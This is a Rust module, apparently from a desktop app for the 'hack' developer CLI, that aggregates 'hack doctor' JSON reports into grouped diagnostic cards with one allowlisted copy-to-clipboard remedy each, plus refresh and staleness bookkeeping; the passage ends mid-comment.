//! Doctor view model (DESIGN.md section 3).
//!
//! Turns several `hack doctor --json` runs (one outside any project, one per
//! registered project) into cards grouped by area:
//! - Machine-wide findings are shown once, whichever runs reported them.
//! - Project findings carry the projects they affect (name and checkout).
//! - Only an explicit `ok` counts as passed; a missing or unfamiliar status
//!   is a "Could not check" card, never a pass.
//! - Each card has exactly one action: copy one exact command (with
//!   `--path '<root>'` for project repairs) or open a doc. A one-click "Run"
//!   waits for the CLI to report fix kinds (design request R7a).
//! - A run that failed or was not started keeps the view from ever looking
//!   clean.
//!
//! Pure: no I/O. Reading the reports lives in [`crate::source`].

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use crate::models::{DoctorCheck, DoctorReport};
use crate::state::Tone;

/// Where a check belongs in the Doctor view, in display order.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum Area {
    Engine,
    RoutingDns,
    Certificates,
    Daemon,
    EnvSecrets,
    ProjectFiles,
    Native,
    Other,
}

impl Area {
    #[must_use]
    pub fn label(self) -> &'static str {
        match self {
            Self::Engine => "Engine",
            Self::RoutingDns => "Routing and DNS",
            Self::Certificates => "Certificates",
            Self::Daemon => "Daemon",
            Self::EnvSecrets => "Env and secrets",
            Self::ProjectFiles => "Project files",
            Self::Native => "Native",
            Self::Other => "Other",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Scope {
    Machine,
    Project,
}

/// Area and scope for a check `id` as `src/commands/doctor.ts` names it.
/// `None` for ids this table does not know (shown under "Other").
#[must_use]
pub fn classify(id: &str) -> Option<(Area, Scope)> {
    use Area::*;
    use Scope::*;
    if id.starts_with("docker plugin: ") {
        return Some((Engine, Machine));
    }
    let exact = match id {
        "install-path"
        | "install-capabilities"
        | "install-home-version"
        | "install-global-stack"
        | "hack binaries"
        | "mcp config" => (Engine, Machine),
        "install-daemon-version" | "install-shared-home" | "install-leftovers" => (Daemon, Machine),
        "docker"
        | "docker compose"
        | "docker daemon"
        | "docker plugin discovery"
        | "bun"
        | "mutagen"
        | "brew"
        | "brew (optional)"
        | "dnsmasq"
        | "dnsmasq (optional)"
        | "mkcert"
        | "mkcert (optional)"
        | "gum"
        | "gum (optional)"
        | "fzf"
        | "fzf (optional)"
        | "tmux"
        | "tmux (sessions)"
        | "go"
        | "go (optional)"
        | "caddy"
        | "caddy (optional)"
        | "asdf"
        | "asdf (optional)" => (Engine, Machine),
        // Dev performance (doctor-dev-performance.ts): image architecture
        // against the engine's, and the Compose file's own settings.
        "compose backend features" | "emulated services" | "shared volume architectures" => {
            (Engine, Project)
        }
        "proxy ports"
        | "proxy network"
        | "dnsmasq:53"
        | "coredns forwarding"
        | "linux dns route"
        | "global files"
        | "grafana"
        | "browser local network" => (RoutingDns, Machine),
        // Each project's internal host mapping (doctor.ts checkCaddyHostMapping).
        "caddy hosts" | "DEV_HOST" => (RoutingDns, Project),
        "caddy local ca"
        | "host tls trust"
        | "host ca bundle"
        | "local ca trust"
        | "superseded caddy roots" => (Certificates, Machine),
        "daemon"
        | "daemon service"
        | "autostart login service"
        | "gateway config"
        | "gateway tokens" => (Daemon, Machine),
        "env key"
        | "env mode"
        | "env materialization"
        | "env overlay warnings"
        | "worktree keys"
        | "secret store"
        | "secret integrity"
        | "secrets hygiene"
        | "compose env at rest"
        | "env override coverage"
        | "env freshness" => (EnvSecrets, Project),
        "project registry" => (ProjectFiles, Machine),
        "project"
        | "runtime hygiene"
        | "lifecycle hygiene"
        | "compose networks"
        | "generated files"
        | "native config"
        | "hack gitignore"
        | "worktree instances"
        | "sessions mux"
        | "polling watchers"
        | "dev image tags"
        | "shared source installs"
        | "root-owned checkout files"
        | "prerequisites"
        | "lifecycle supervisor" => (ProjectFiles, Project),
        "native host dns"
        | "native hack.local route"
        | "native hack.local repair"
        | "native root trust"
        | "native ca repair"
        | "native runtime setup"
        | "native https owner"
        | "native https route"
        | "native disk usage"
        | "native temporary aliases"
        | "native pool idle"
        | "native start capacity" => (Native, Machine),
        "native settings"
        | "native source size"
        | "amd64 emulation"
        | "native data services"
        | "native process wrappers"
        | "native image builder" => (Native, Project),
        _ => return prefixed(id),
    };
    Some(exact)
}

fn prefixed(id: &str) -> Option<(Area, Scope)> {
    if id.starts_with("resolver:")
        || id.starts_with("dnsmasq.conf:")
        || id.starts_with("dnsmasq:")
        || id.starts_with("dns:")
        || id.starts_with("network:")
    {
        return Some((Area::RoutingDns, Scope::Machine));
    }
    if id.starts_with("prerequisite ") {
        return Some((Area::ProjectFiles, Scope::Project));
    }
    if id.starts_with("native ") {
        return Some((Area::Native, Scope::Project));
    }
    if id.ends_with("(optional)") || id.ends_with("(sessions)") {
        return Some((Area::Engine, Scope::Machine));
    }
    None
}

/// Checks the CLI runs both outside a project (auditing the global Hack
/// home) and inside one: their scope follows the run that reported them.
/// (`sessions mux` resolves the global `sessions.mux` setting outside a
/// project, doctor.ts checkSessionsMuxConfig.)
const RUN_SCOPED_IDS: &[&str] = &["secrets hygiene", "sessions mux"];

/// The single action a card offers.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum CardAction {
    /// Copy this exact command; the user runs it (in a terminal for admin steps).
    Copy(String),
    /// Open this documentation page.
    OpenDoc(String),
}

/// An authored Hack CLI recipe, without an executable or environment.
/// Consumers must bind `argv()` to their selected, checked CLI context and
/// retain their own action-admission rules. A recipe is not permission to run
/// a fix: standalone Doctor remains copy-only until R7a/R7b.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AuthoredRemedy {
    fixed: &'static str,
    project_name: Option<String>,
    project_root: Option<PathBuf>,
}

impl AuthoredRemedy {
    fn fixed(command: &'static str) -> Self {
        Self {
            fixed: command,
            project_name: None,
            project_root: None,
        }
    }

    /// Arguments only: no `hack` executable, shell parsing or environment.
    /// Dynamic names and roots remain individual arguments, including roots
    /// that contain whitespace, quotes, newlines or non-UTF-8 bytes.
    #[must_use]
    pub fn argv(&self) -> Vec<std::ffi::OsString> {
        // Only authored static constants reach `fixed`; finding text never
        // supplies these words. Dynamic values are appended separately.
        let mut args: Vec<_> = self
            .fixed
            .split_ascii_whitespace()
            .skip(1)
            .map(std::ffi::OsString::from)
            .collect();
        if let Some(name) = &self.project_name {
            args.extend(["--project".into(), name.into()]);
        }
        if let Some(root) = &self.project_root {
            args.extend(["--path".into(), root.as_os_str().into()]);
        }
        args
    }

    #[must_use]
    pub fn project_root(&self) -> Option<&Path> {
        self.project_root.as_deref()
    }

    /// Standalone copy display uses `hack` from the user's terminal PATH.
    /// Context-aware consumers must render from `argv()` and their checked
    /// executable/environment instead of copying or parsing this string.
    #[must_use]
    pub fn standalone_command(&self) -> String {
        let mut command = self.fixed.to_owned();
        if let Some(name) = &self.project_name {
            command.push_str(&format!(" --project {}", shell_quote(name)));
        }
        if let Some(root) = &self.project_root {
            command.push_str(&format!(" --path {}", shell_quote(&root.to_string_lossy())));
        }
        command
    }
}

const DOCS: &str = "https://github.com/hack-dance/hack/blob/next/docs/";

fn doc_for(id: &str, area: Area) -> String {
    let page = match (id, area) {
        ("browser local network", _) => "guides/macos-browser-network.md",
        (_, Area::Engine) => "guides/getting-started.md",
        (_, Area::RoutingDns) if cfg!(target_os = "linux") => "guides/linux-setup.md",
        (_, Area::RoutingDns) => "guides/getting-started.md",
        (_, Area::Certificates) if cfg!(target_os = "linux") => "guides/linux-certificate-trust.md",
        (_, Area::Certificates) => "guides/macos-certificate-trust.md",
        (_, Area::Daemon) => "architecture.md#daemon-hackd",
        (_, Area::EnvSecrets) => "env.md",
        (_, Area::ProjectFiles) => "guides/init-project.md",
        (_, Area::Native) => "native",
        (_, Area::Other) => "cli.md",
    };
    format!("{DOCS}{page}")
}

/// Quote one argument for a POSIX shell.
#[must_use]
pub fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

/// Daemon repairs depend on the state the check reports (doctor-daemon.ts).
fn daemon_command(id: &str, detail: &str) -> Option<AuthoredRemedy> {
    if detail.contains("candidate") {
        return None;
    }
    let d = detail.to_ascii_lowercase();
    let cmd = match id {
        "daemon" if d.contains("incompatible") => "hack daemon restart",
        "daemon" if d.contains("stale pid/socket") || d.contains("not running") => {
            "hack daemon start"
        }
        "daemon service" if d.contains("stale") || d.contains("not installed") => {
            "hack daemon install"
        }
        _ => return None,
    };
    Some(AuthoredRemedy::fixed(cmd))
}

/// Project repairs that `hack doctor --fix` applies for one checkout.
const PROJECT_FIX_IDS: &[&str] = &[
    "generated files",
    "hack gitignore",
    "runtime hygiene",
    "lifecycle hygiene",
    "secrets hygiene",
];

/// `caddy hosts` is the project's own host mapping, regenerated by a
/// restart, not by `doctor --fix` (doctor.ts checkCaddyHostMapping).
const PROJECT_RESTART_IDS: &[&str] = &["caddy hosts"];

/// Commands that act on one project and so need `--path '<root>'`.
const PROJECT_COMMANDS: &[&str] = &[
    "hack restart",
    "hack down",
    "hack up",
    "hack doctor",
    "hack env materialize",
];

/// Fixed remedies the CLI names in check details. Detail text can carry
/// project-controlled strings, so only these are copied verbatim.
const KNOWN_REMEDIES: &[&str] = &[
    "hack daemon clear",
    "hack daemon install",
    "hack daemon restart",
    "hack daemon start",
    "hack doctor",
    "hack doctor --fix",
    "hack doctor --migrate-env-config",
    "hack down",
    "hack env materialize",
    "hack global install",
    "hack global trust",
    "hack global up",
    "hack projects prune",
    "hack restart",
    "hack up",
    "hack x gateway token-create",
];

/// `hack projects prune --project <name>` interpolates the checkout's own
/// (unvalidated) project name, so the name must be plain and is quoted.
const PRUNE_PROJECT: &str = "hack projects prune --project ";

fn is_plain_name(s: &str) -> bool {
    !s.is_empty()
        && !s.starts_with('-')
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

/// The command a check names in its own detail ("… (run: hack restart)"),
/// when it is a known remedy. The last `(run: …)` group is used even when
/// diagnostic text follows it (lifecycle hygiene appends the supervisor's
/// identity: "… (run: hack down); /path/hack-lifecycle-supervisor (v)").
/// Anything other than a known remedy yields `None` (the card falls back to
/// its documented default), so a hostile project name can never put a shell
/// program on the clipboard.
fn remedy_in_detail(detail: &str) -> Option<AuthoredRemedy> {
    let detail = detail.trim();
    let start = detail.rfind("(run: ")? + "(run: ".len();
    let end = start + detail[start..].find(')')?;
    let cmd = detail[start..end].trim();
    if let Some(fixed) = KNOWN_REMEDIES.iter().find(|fixed| **fixed == cmd) {
        return Some(AuthoredRemedy::fixed(fixed));
    }
    let name = cmd.strip_prefix(PRUNE_PROJECT)?;
    is_plain_name(name).then(|| AuthoredRemedy {
        project_name: Some(name.to_owned()),
        ..AuthoredRemedy::fixed("hack projects prune")
    })
}

fn with_path(mut recipe: AuthoredRemedy, root: &Path) -> AuthoredRemedy {
    recipe.project_root = Some(root.to_owned());
    recipe
}

/// The one exact command for a card, or `None` when only a doc applies.
fn command_for(id: &str, area: Area, detail: &str, affected: &Affected) -> Option<AuthoredRemedy> {
    let preview = match id {
        "install-path" => Some("hack doctor --fix --only install-path --json"),
        "install-capabilities" => Some("hack update --check --json --observe"),
        "install-daemon-version" => Some("hack doctor --fix --only install-daemon-version --json"),
        "install-shared-home" => Some("hack doctor --fix --only install-shared-home --json"),
        "install-home-version" => Some("hack upgrade check --json"),
        "install-global-stack" => Some("hack global install --plan --json"),
        "install-leftovers" => Some("hack doctor --fix --only install-leftovers --json"),
        _ => None,
    };
    if let Some(command) = preview {
        return Some(AuthoredRemedy::fixed(command));
    }
    if matches!(id, "daemon" | "daemon service") {
        // The CLI's own named remedy wins: it knows cases the status words
        // do not show (an incompatible systemd hackd needs `install`, and
        // `restart` refuses it).
        return remedy_in_detail(detail).or_else(|| daemon_command(id, detail));
    }
    match affected {
        Affected::Machine if !id.starts_with("native ") && remedy_in_detail(detail).is_some() => {
            remedy_in_detail(detail)
        }
        Affected::Machine => match id {
            "caddy local ca" | "host tls trust" | "local ca trust" => {
                Some(AuthoredRemedy::fixed("hack global trust"))
            }
            "browser local network" => None,
            _ if area == Area::RoutingDns => Some(AuthoredRemedy::fixed("hack global install")),
            _ => None,
        },
        // One exact command needs exactly one non-native checkout. The
        // check's own remedy wins; project commands get that checkout's path.
        Affected::Projects(ps) => match ps.as_slice() {
            [p] if !p.native => {
                let root = p.root.as_ref()?;
                if let Some(cmd) = remedy_in_detail(detail) {
                    return Some(
                        if PROJECT_COMMANDS.iter().any(|c| cmd.fixed.starts_with(c)) {
                            with_path(cmd, root)
                        } else {
                            cmd
                        },
                    );
                }
                if PROJECT_RESTART_IDS.contains(&id) {
                    Some(with_path(AuthoredRemedy::fixed("hack restart"), root))
                } else if PROJECT_FIX_IDS.contains(&id) {
                    Some(with_path(AuthoredRemedy::fixed("hack doctor --fix"), root))
                } else {
                    None
                }
            }
            _ => None,
        },
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    Error,
    Warn,
    /// The check reported no status, or one this app does not know.
    CouldNotCheck,
}

/// A project a finding belongs to.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub struct ProjectRef {
    pub name: String,
    pub root: Option<PathBuf>,
    pub native: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Affected {
    Machine,
    Projects(Vec<ProjectRef>),
}

impl Affected {
    #[must_use]
    pub fn label(&self) -> String {
        match self {
            Self::Machine => "Affected: machine".into(),
            Self::Projects(p) => format!(
                "Affected: {}",
                p.iter()
                    .map(|p| p.name.as_str())
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
        }
    }

    #[must_use]
    pub fn includes(&self, project: &str) -> bool {
        matches!(self, Self::Projects(ps) if ps.iter().any(|p| p.name == project))
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Card {
    pub id: String,
    pub area: Area,
    pub severity: Severity,
    pub detail: String,
    pub affected: Affected,
    pub action: CardAction,
    /// Authored argv for context binding; never parse `action` display text.
    pub authored_remedy: Option<AuthoredRemedy>,
    /// Design request that would allow a safe one-click fix (the CLI
    /// reporting a fix kind). Internal metadata: never shown in the UI.
    pub needs: &'static str,
}

/// One `hack doctor --json` run: outside any project (`project: None`) or
/// for one registered project.
#[derive(Debug, Clone, PartialEq)]
pub struct DoctorRun {
    pub project: Option<String>,
    pub root: Option<PathBuf>,
    pub native: bool,
    /// Source verified exact CLI root selection and unchanged marker identity
    /// before/after the native read. Check ids alone never prove a checkout.
    pub exact_native_root: bool,
    /// False for local preflight notes: no CLI checks ran.
    pub probe_started: bool,
    pub result: Result<DoctorReport, String>,
}

impl DoctorRun {
    #[must_use]
    pub fn machine(result: Result<DoctorReport, String>) -> Self {
        Self {
            project: None,
            root: None,
            native: false,
            exact_native_root: false,
            probe_started: true,
            result,
        }
    }

    #[must_use]
    pub fn project(name: &str, root: &str, result: Result<DoctorReport, String>) -> Self {
        Self {
            project: Some(name.into()),
            root: Some(root.into()),
            native: false,
            exact_native_root: false,
            probe_started: true,
            result,
        }
    }

    /// A unique result from the exact, observed checkout. An absent or duplicate
    /// result cannot enroll a repair or confirm that it worked.
    #[must_use]
    pub fn checked_project_finding(&self, id: &str) -> Option<&DoctorCheck> {
        let report = self.result.as_ref().ok()?;
        if self.project.is_none() || !self.probe_started || !project_evidence(self, report) {
            return None;
        }
        let mut matches = report.checks.iter().filter(|check| check.id == id);
        let check = matches.next()?;
        matches.next().is_none().then_some(check)
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DoctorView {
    /// Areas in display order, each with its cards (errors first).
    pub groups: Vec<(Area, Vec<Card>)>,
    /// Distinct checks that reported an explicit `ok` and no failure elsewhere.
    pub passed: usize,
    pub native_pool: Option<crate::models::NativePoolReport>,
    pub passed_checks: Vec<(String, Option<String>)>,
    /// Runs that produced no report: (project or "machine", reason).
    pub failed_runs: Vec<(String, String)>,
    pub projects_total: usize,
    pub projects_checked: usize,
    pub machine_checked: bool,
    /// The project list could not be read, so no project was checked.
    pub projects_unread: bool,
}

impl DoctorView {
    /// Cards needing attention; the sidebar badge.
    #[must_use]
    pub fn attention_count(&self) -> usize {
        self.groups.iter().map(|(_, c)| c.len()).sum()
    }

    #[must_use]
    pub fn has_errors(&self) -> bool {
        self.cards().any(|c| c.severity == Severity::Error)
    }

    pub fn cards(&self) -> impl Iterator<Item = &Card> {
        self.groups.iter().flat_map(|(_, c)| c)
    }

    /// Clean only when every run succeeded and nothing was found.
    #[must_use]
    pub fn is_clean(&self) -> bool {
        self.machine_checked
            && self.failed_runs.is_empty()
            && self.groups.is_empty()
            && !self.projects_unread
    }

    /// Projects not checked because their folder is gone: stale registry
    /// entries, fixed together by `hack projects prune`.
    pub fn stale_projects(&self) -> impl Iterator<Item = &str> {
        self.failed_runs
            .iter()
            .filter(|(_, why)| why == NOT_CHECKED_MISSING)
            .map(|(who, _)| who.as_str())
    }

    /// Runs that failed for any other reason, with that reason.
    pub fn unchecked_runs(&self) -> impl Iterator<Item = &(String, String)> {
        self.failed_runs
            .iter()
            .filter(|(_, why)| why != NOT_CHECKED_MISSING)
    }

    /// Error red; anything found or unchecked amber; green only when clean.
    #[must_use]
    pub fn tone(&self) -> Tone {
        if self.has_errors() {
            Tone::Error
        } else if self.is_clean() {
            Tone::Ok
        } else {
            Tone::Warn
        }
    }

    /// "Checked 3 of 5 projects; 2 could not be checked", when not complete.
    #[must_use]
    pub fn coverage_line(&self) -> Option<String> {
        if self.machine_checked && self.failed_runs.is_empty() && !self.projects_unread {
            return None;
        }
        let missing = self.projects_total - self.projects_checked;
        let mut parts = Vec::new();
        if self.projects_total > 0 {
            parts.push(format!(
                "Checked {} of {} projects",
                self.projects_checked, self.projects_total
            ));
            if missing > 0 {
                parts.push(format!("{missing} could not be checked"));
            }
        }
        if self.projects_unread {
            parts.push("the project list could not be read, so no projects were checked".into());
        }
        if !self.machine_checked {
            parts.push("machine checks did not run".into());
        }
        Some(parts.join("; "))
    }

    /// Findings that name `project`.
    #[must_use]
    pub fn findings_for(&self, project: &str) -> usize {
        self.cards()
            .filter(|c| c.affected.includes(project))
            .count()
    }
}

fn severity(status: &str) -> Result<Option<Severity>, ()> {
    match status {
        "ok" => Ok(None),
        "error" => Ok(Some(Severity::Error)),
        "warn" => Ok(Some(Severity::Warn)),
        _ => Err(()),
    }
}

type ProjectKey = (String, Severity, String);

/// Legacy Compose output identifies the selected Hack directory. Native
/// output has no project row, so require a known project-scoped check.
pub(crate) fn project_evidence(run: &DoctorRun, report: &DoctorReport) -> bool {
    let Some(root) = &run.root else { return false };
    if adopted_project_evidence(root, report) {
        return true;
    }
    if run.native {
        return run.exact_native_root
            && report.checks.iter().any(|c| {
                matches!(
                    c.id.as_str(),
                    "env key"
                        | "secret integrity"
                        | "compose backend features"
                        | "native settings"
                        | "native source size"
                        | "amd64 emulation"
                )
            });
    }
    report.checks.iter().any(|c| {
        c.id == "project"
            && c.status == "ok"
            && c.detail
                .strip_prefix("Found .hack/ (or legacy .dev/) at ")
                .is_some_and(|p| {
                    let path = Path::new(p);
                    path == root.join(".hack") || path == root.join(".dev")
                })
    })
}

pub(crate) fn adopted_project_evidence(root: &Path, report: &DoctorReport) -> bool {
    let prefix = format!(
        "Adopted Compose project at {}",
        root.join(".hack").display()
    );
    report.checks.iter().any(|c| c.id == "project" && match c.detail.strip_prefix(&prefix) {
        Some(" ('hack config adopt'). Its Compose inputs belong to the adoption; adopted commands support retained-container start, restart, stop, ps, logs and exec.") => c.status == "ok",
        Some(" has a pending or interrupted adoption operation. Use explicit adoption recovery before other project commands; values omitted.") => c.status == "warn",
        _ => false,
    })
}

/// Aggregate runs into the Doctor view.
#[must_use]
pub fn aggregate(runs: &[DoctorRun]) -> DoctorView {
    let mut machine: BTreeMap<String, (Area, Severity, String)> = BTreeMap::new();
    let mut project: BTreeMap<ProjectKey, (Area, Vec<ProjectRef>)> = BTreeMap::new();
    let mut ok: BTreeMap<(String, Option<String>), ()> = BTreeMap::new();
    let mut failing: BTreeMap<(String, Option<String>), ()> = BTreeMap::new();
    let mut failed_runs = Vec::new();
    let projects_total = runs.iter().filter(|r| r.project.is_some()).count();
    let mut projects_checked = 0;
    let mut machine_checked = false;
    let mut native_pool = None;

    for run in runs {
        let report = match &run.result {
            Ok(r) => r,
            Err(why) => {
                failed_runs.push((
                    run.project.clone().unwrap_or_else(|| "machine".into()),
                    why.clone(),
                ));
                continue;
            }
        };
        let project_proven = run.project.is_none() || project_evidence(run, report);
        if let Some(name) = &run.project {
            if project_proven {
                projects_checked += 1;
            } else {
                failed_runs.push((
                    name.clone(),
                    "could not check (no exact project evidence)".into(),
                ));
            }
        } else {
            if report.checks.is_empty() {
                failed_runs.push(("machine".into(), "could not check (empty report)".into()));
                continue;
            }
            machine_checked |= run.probe_started;
        }
        for DoctorCheck {
            id,
            status,
            detail,
            native_pool: pool,
            ..
        } in &report.checks
        {
            if id == "native pool idle"
                && (native_pool.is_none() || run.project.is_none())
                && let Some(pool) = pool
            {
                native_pool = Some(*pool);
            }
            let (area, scope) = classify(id).unwrap_or((
                Area::Other,
                if run.project.is_some() {
                    Scope::Project
                } else {
                    Scope::Machine
                },
            ));
            let scope = if RUN_SCOPED_IDS.contains(&id.as_str()) {
                if run.project.is_some() {
                    Scope::Project
                } else {
                    Scope::Machine
                }
            } else {
                scope
            };
            // An unproven checkout cannot own project findings, but its
            // machine diagnostics remain useful (notably native trust).
            if !project_proven && scope == Scope::Project {
                continue;
            }
            // A project check outside any project has no project to name.
            let owner = match (scope, &run.project) {
                (Scope::Machine, _) => None,
                (Scope::Project, Some(p)) => Some(ProjectRef {
                    name: p.clone(),
                    root: run.root.clone(),
                    native: run.native,
                }),
                (Scope::Project, None) => continue,
            };
            let key = (id.clone(), owner.as_ref().map(|o| o.name.clone()));
            let (sev, detail) = match severity(status) {
                Ok(None) => {
                    ok.insert(key, ());
                    continue;
                }
                Ok(Some(s)) => (s, detail.clone()),
                Err(()) => (
                    Severity::CouldNotCheck,
                    if !detail.is_empty() {
                        detail.clone()
                    } else if status.is_empty() {
                        "The check reported no status".into()
                    } else {
                        format!("The check reported an unknown status {status:?}")
                    },
                ),
            };
            failing.insert(key, ());
            match owner {
                None => {
                    let entry = machine
                        .entry(id.clone())
                        .or_insert((area, sev, detail.clone()));
                    if sev < entry.1 {
                        *entry = (area, sev, detail);
                    }
                }
                Some(p) => {
                    let entry = project
                        .entry((id.clone(), sev, detail))
                        .or_insert((area, Vec::new()));
                    if !entry.1.iter().any(|q| q.name == p.name) {
                        entry.1.push(p);
                    }
                }
            }
        }
    }

    let card = |id: &str, area: Area, severity: Severity, detail: String, affected: Affected| {
        let authored_remedy = if severity == Severity::CouldNotCheck {
            None
        } else {
            command_for(id, area, &detail, &affected)
        };
        let action = match &authored_remedy {
            None => CardAction::OpenDoc(doc_for(id, area)),
            Some(recipe) => CardAction::Copy(recipe.standalone_command()),
        };
        Card {
            id: id.into(),
            area,
            severity,
            detail,
            affected,
            action,
            authored_remedy,
            needs: "R7a",
        }
    };
    let mut cards: Vec<Card> = machine
        .into_iter()
        .map(|(id, (area, sev, detail))| card(&id, area, sev, detail, Affected::Machine))
        .collect();
    cards.extend(
        project
            .into_iter()
            .map(|((id, sev, detail), (area, mut ps))| {
                ps.sort();
                card(&id, area, sev, detail, Affected::Projects(ps))
            }),
    );
    cards.sort_by(|a, b| {
        (a.area, a.severity, &a.id, a.affected.label()).cmp(&(
            b.area,
            b.severity,
            &b.id,
            b.affected.label(),
        ))
    });

    let mut groups: Vec<(Area, Vec<Card>)> = Vec::new();
    for c in cards {
        match groups.last_mut() {
            Some((area, list)) if *area == c.area => list.push(c),
            _ => groups.push((c.area, vec![c])),
        }
    }
    let passed_checks: Vec<_> = ok
        .into_keys()
        .filter(|k| !failing.contains_key(k))
        .collect();
    DoctorView {
        groups,
        native_pool,
        passed: passed_checks.len(),
        passed_checks,
        failed_runs,
        projects_total,
        projects_checked,
        machine_checked,
        projects_unread: false,
    }
}

/// Why a project with a missing folder has no Doctor report. Doctor never
/// probes such a row; the view groups these into one stale-entries row.
pub const NOT_CHECKED_MISSING: &str = "not checked (checkout missing)";

/// Result of the last doctor refresh.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub enum DoctorState {
    /// Doctor has not finished a run in this session.
    #[default]
    NeverRun,
    Loaded(DoctorView),
    /// No run produced a report.
    Error(String),
}

impl DoctorState {
    #[must_use]
    pub fn from_runs(runs: &[DoctorRun]) -> Self {
        if !runs.is_empty() && runs.iter().all(|r| r.result.is_err()) {
            let why = runs
                .iter()
                .find_map(|r| r.result.as_ref().err())
                .cloned()
                .unwrap_or_default();
            return Self::Error(why);
        }
        Self::Loaded(aggregate(runs))
    }
}

/// What identifies a doctor target: name, checkout, backend, missing state
/// and the URL its read names (native projects: a changed host makes the
/// DNS evidence stale).
pub type TargetKey = (String, PathBuf, bool, bool, Option<String>);

fn sorted(targets: Option<&[TargetKey]>) -> Option<Vec<TargetKey>> {
    targets.map(|t| {
        let mut t = t.to_vec();
        t.sort();
        t
    })
}

/// Should the app start a doctor run on its own now? Only while the Doctor
/// pane is shown in a visible window, and only when the result is missing,
/// old or stale. ("Check again" always runs.)
#[must_use]
pub fn should_auto_refresh(
    pane_shown: bool,
    window_visible: bool,
    pane: &DoctorPane,
    now: Instant,
) -> bool {
    pane_shown && window_visible && pane.needs_refresh(now)
}

/// How often a visible Doctor pane refreshes, and when reopening re-runs.
pub const REFRESH_EVERY: Duration = Duration::from_secs(600);

/// What happened to a finished run.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Finish {
    /// A newer run started meanwhile: this result was dropped.
    Discarded,
    Applied,
    /// Applied, but the project set changed while it ran: shown as stale;
    /// the caller starts a new run.
    AppliedStale,
}

/// Doctor pane state: the last result plus refresh bookkeeping.
#[derive(Debug, Clone, Default)]
pub struct DoctorPane {
    pub result: DoctorState,
    generation: u64,
    in_flight: Option<(u64, Option<Vec<TargetKey>>, Instant)>,
    observed_at: Option<Instant>,
    checked_at: Option<Instant>,
    /// The targets the shown result checked (`None`: the project list
    /// could not be read).
    checked_targets: Option<Vec<TargetKey>>,
    /// The project set changed while the shown result was being made.
    pub stale: bool,
    /// Show only findings for this project (from a project header link).
    pub filter: Option<String>,
}

impl DoctorPane {
    /// The app now runs another Hack CLI: forget the result and any run in
    /// flight. The generation keeps counting, so a run started under the
    /// previous CLI can never be taken for a later one.
    pub fn source_changed(&mut self) {
        self.result = DoctorState::NeverRun;
        self.in_flight = None;
        self.observed_at = None;
        self.checked_at = None;
        self.checked_targets = None;
        self.stale = false;
        self.filter = None;
    }

    /// Start a run for these targets (`None`: the project list could not
    /// be read, so only machine checks run); returns its generation.
    pub fn begin(&mut self, targets: Option<&[TargetKey]>) -> u64 {
        self.generation += 1;
        self.in_flight = Some((self.generation, sorted(targets), Instant::now()));
        self.generation
    }

    /// The registered targets changed (or became readable) since the shown
    /// result was made: mark it stale so it is checked again. A run in
    /// flight compares its own targets when it finishes.
    pub fn targets_seen(&mut self, current: Option<&[TargetKey]>) {
        if self.checked_at.is_some()
            && !self.is_loading()
            && sorted(current) != self.checked_targets
        {
            self.stale = true;
        }
    }

    #[must_use]
    pub fn is_loading(&self) -> bool {
        self.in_flight.is_some()
    }

    /// A run finished. `current` is the registered target set now; a
    /// change of name, checkout or backend makes the result stale.
    pub fn finish(
        &mut self,
        generation: u64,
        runs: &[DoctorRun],
        current: Option<&[TargetKey]>,
        now: Instant,
    ) -> Finish {
        let Some((g, targets, started_at)) = self.in_flight.take() else {
            return Finish::Discarded;
        };
        if g != generation {
            self.in_flight = Some((g, targets, started_at));
            return Finish::Discarded;
        }
        self.result = DoctorState::from_runs(runs);
        if let (DoctorState::Loaded(v), None) = (&mut self.result, &targets) {
            // Machine checks ran, but no project was: never "all clear".
            v.projects_unread = true;
        }
        self.observed_at = Some(started_at);
        self.checked_at = Some(now);
        self.stale = sorted(current) != targets;
        self.checked_targets = targets;
        if self.stale {
            Finish::AppliedStale
        } else {
            Finish::Applied
        }
    }

    /// Never run, stale, or the last result is at least [`REFRESH_EVERY`] old.
    #[must_use]
    pub fn needs_refresh(&self, now: Instant) -> bool {
        !self.is_loading()
            && (self.stale
                || self
                    .checked_at
                    .is_none_or(|t| now.saturating_duration_since(t) >= REFRESH_EVERY))
    }

    /// Start time of the accepted result while it still describes the current targets.
    #[must_use]
    pub fn fresh_observation(&self, now: Instant) -> Option<Instant> {
        self.observed_at.filter(|_| {
            !self.stale
                && self
                    .checked_at
                    .is_some_and(|t| now.saturating_duration_since(t) < REFRESH_EVERY)
        })
    }

    #[must_use]
    pub fn age_label(&self, now: Instant) -> Option<String> {
        let mins = now.saturating_duration_since(self.checked_at?).as_secs() / 60;
        Some(match mins {
            0 => "Checked just now".into(),
            1 => "Checked 1 min ago".into(),
            n => format!("Checked {n} min ago"),
        })
    }

    /// Sidebar tone: grey until a run finished or when none produced a
    /// report; never green unless every run was clean.
    #[must_use]
    pub fn tone(&self) -> Tone {
        if self.stale {
            return Tone::Warn;
        }
        match &self.result {
            DoctorState::Loaded(v) => v.tone(),
            DoctorState::NeverRun => Tone::Idle,
            DoctorState::Error(_) => Tone::Warn,
        }
    }

    #[must_use]
    pub fn findings_for(&self, project: &str) -> usize {
        match &self.result {
            DoctorState::Loaded(v) => v.findings_for(project),
            _ => 0,
        }
    }
}

/// Directories the CLI treats as a project's Hack directory
/// (`HACK_PROJECT_DIR_PRIMARY`, `HACK_PROJECT_DIR_LEGACY`).
const PROJECT_DIRS: &[&str] = &[".hack", ".dev"];
/// Files inside those directories that make a project
/// (`PROJECT_COMPOSE_FILENAME`, `PROJECT_CONFIG_FILENAME`,
